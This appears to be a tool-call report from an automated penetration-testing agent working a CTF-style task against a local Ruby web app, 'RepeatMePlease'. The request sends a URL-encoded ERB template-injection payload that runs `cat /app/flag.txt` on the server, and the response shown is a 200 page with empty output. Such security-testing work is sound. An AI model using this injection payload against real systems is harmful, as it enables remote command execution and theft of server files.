# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3
- **Identifier**: read_flag_from_app
- **Call ID**: 3JP1XreUfdDdEQsq8wnrXjjVtpV

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
https: auto
max-body-size: 8192
method: GET
packet: |-
    POST /generate HTTP/1.1
    Host: 127.0.0.1:4567
    Content-Type: application/x-www-form-urlencoded
    User-Agent: Mozilla/5.0

    sentence={{PATH}}&number=1
paths: '%3C%25%3D+%60cat+%2Fapp%2Fflag.txt%60+%25%3E'
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 1, Delay: 0.00s, Timeout: 10s
[info] Starting sequential batch requests...
[info] [1/1] %3C%25%3D+%60cat+%2Fapp%2Fflag.txt%60+%25%3E -> Status: 200, Size: 1742 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3551267845.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: %3C%25%3D+%60cat+%2Fapp%2Fflag.txt%60+%25%3E
Status: 200
Size: 1742 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 1; mode=block
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Content-Length: 1742

<!doctype html>
<html lang="en">
  <head> 
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
 
    <link href="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/css/bootstrap.min.css" rel="stylesheet">

    <title>RepeatMePlease</title>
  </head>
  <body> 
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
      <a class="navbar-brand" href="#">RepeatMePlease</a>
      <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarNav" aria-controls="navbarNav" aria-expanded="false" aria-label="Toggle navigation">
        <span class="navbar-toggler-icon"></span>
      </button>
      <div class="collapse navbar-collapse" id="navbarNav">
        <ul class="navbar-nav ml-auto">
          <li class="nav-item">
            <a class="nav-link" href="/">Home</a>
          </li>
        </ul>
      </div>
    </nav>
 
    <div class="container mt-5">
      <div class="row">
        <div class="col-md-6 offset-md-3">
          <div class="card">
            <div class="card-header">
              Generated your sentence for 1 times
            </div>
            <div class="card-body">
              
                <p>
</p>
                <hr>
              
            </div>
          </div>
        </div>
      </div>
    </div>

    <!-- Optional JavaScript -->
    <!-- jQuery first, then Popper.js, then Bootstrap JS -->
    <script src="https://code.jquery.com/jquery-3.5.1.slim.min.js"></script>
    <script src="https://cdn.jsdelivr.net/npm/@popperjs/core@2.5.4/dist/umd/popper.min.js"></script>
    <script src="https://maxcdn.bootstrapcdn.com/bootstrap/4.5.2/js/bootstrap.min.js"></script>
  </body>
</html>


 



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      %3C%25%3D+%60cat+%2Fapp%2Fflag.txt%60+%25%3E       200      1742      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
